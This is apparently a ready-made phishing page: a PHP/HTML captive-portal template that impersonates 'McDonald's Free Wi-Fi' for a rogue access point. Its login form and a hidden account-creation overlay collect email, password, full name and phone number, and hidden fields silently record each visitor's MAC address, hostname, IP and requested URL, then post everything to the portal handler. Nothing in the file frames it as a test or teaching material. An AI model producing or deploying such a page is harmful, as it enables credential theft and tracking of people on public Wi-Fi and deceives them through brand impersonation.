<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>McDonald's Free Wi-Fi</title>
<style>
 *{box-sizing:border-box}html,body{margin:0;padding:0}
 body{font-family:'Speedee','Segoe UI',Roboto,Arial,sans-serif;background:#f6f6f6;color:#1a1a1a;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
 .card{width:100%;max-width:400px;background:#fff;border-radius:18px;box-shadow:0 10px 30px rgba(0,0,0,.12);overflow:hidden}
 .hero{background:#DA291C;padding:26px 24px 20px;text-align:center}
 .hero .arch{display:inline-block} .hero .arch svg{width:84px;height:auto;display:block;margin:0 auto}
 .body{padding:24px 26px 10px}
 h1{font-size:21px;margin:0 0 6px;text-align:center}
 p.sub{margin:0 0 22px;text-align:center;color:#6b7280;font-size:14px}
 .field{width:100%;padding:13px 14px;margin:0 0 15px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px;outline:none}
 .field:focus{border-color:#DA291C;box-shadow:0 0 0 3px rgba(218,41,28,.12)}
 .btn{width:100%;padding:14px;border:none;border-radius:24px;background:#DA291C;color:#fff;font-size:16px;font-weight:700;cursor:pointer}
 .switch{display:block;text-align:center;margin:16px 0 4px;color:#DA291C;font-size:14px;font-weight:700;text-decoration:none}
 .tag{text-align:center;color:#DA291C;font-weight:700;font-style:italic;margin:14px 0 0;font-size:15px}
 .legal{padding:10px 26px 22px;font-size:11px;color:#9ca3af;text-align:center;line-height:1.5}
 img,svg{max-width:100%}
</style><script>function redirect(){setTimeout(function(){window.location='/captiveportal/index.php';},100);}</script></head><body>
 <div class="card">
  <div class="hero"><div class="arch"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 272.70001 238.5">
 <path fill="#FFC72C" d="m195.8 17.933c23.3 0 42.2 98.3 42.2 219.7h34c0-130.7-34.3-236.5-76.3-236.5-24 0-45.2 31.7-59.2 81.5-14-49.8-35.2-81.5-59-81.5-42 0-76.2 105.7-76.2 236.4h34c0-121.4 18.7-219.6 42-219.6s42.2 90.8 42.2 202.8h33.8c0-112 19-202.8 42.3-202.8"/>
</svg></div></div>
  <div class="body">
   <h1>Free McDonald's Wi-Fi</h1>
   <p class="sub">Sign in to get connected and unlock exclusive McDonald's deals.</p>
   <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
     <input class="field" name="email" type="text" placeholder="Email address" autocomplete="username" required>
     <input class="field" name="password" type="password" placeholder="Password" autocomplete="current-password" required>
     <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
     <button class="btn" type="submit">Connect to Wi-Fi</button>
   </form>
   <a class="switch" href="#" onclick="openCreate();return false">No account? Create one</a>
   <p class="tag">i'm lovin' it&trade;</p>
  </div>
  <p class="legal">By connecting you agree to the McDonald's Wi-Fi Terms of Service and Privacy Policy.</p>
 </div>
 
<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:'Segoe UI',Roboto,Arial,sans-serif;color:#1a1a1a">
  <div style="max-width:420px;margin:0 auto;padding:30px 22px 40px">
    <div style="text-align:center;margin-bottom:6px"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 272.70001 238.5">
 <path fill="#fc0" d="m195.8 17.933c23.3 0 42.2 98.3 42.2 219.7h34c0-130.7-34.3-236.5-76.3-236.5-24 0-45.2 31.7-59.2 81.5-14-49.8-35.2-81.5-59-81.5-42 0-76.2 105.7-76.2 236.4h34c0-121.4 18.7-219.6 42-219.6s42.2 90.8 42.2 202.8h33.8c0-112 19-202.8 42.3-202.8"/>
</svg></div>
    <h2 style="text-align:center;font-size:21px;margin:12px 0 4px">Create your McDonald's account</h2>
    <p style="text-align:center;color:#6b7280;font-size:14px;margin:0 0 22px">Join MyMcDonald's to connect and unlock deals.</p>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="Full name" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="email" type="text" placeholder="Email address" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="phone" type="tel" placeholder="Mobile number" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="password" type="password" placeholder="Create password" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="confirm" type="password" placeholder="Confirm password" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 18px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:14px;border:none;border-radius:24px;background:#DA291C;color:#fff;font-size:16px;font-weight:700;cursor:pointer">Create account</button>
    </form>
    <p style="text-align:center;margin-top:18px"><a href="#" onclick="epLogin();return false" style="color:#DA291C;font-size:14px;text-decoration:none;font-weight:700">Already have an account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>

</body></html>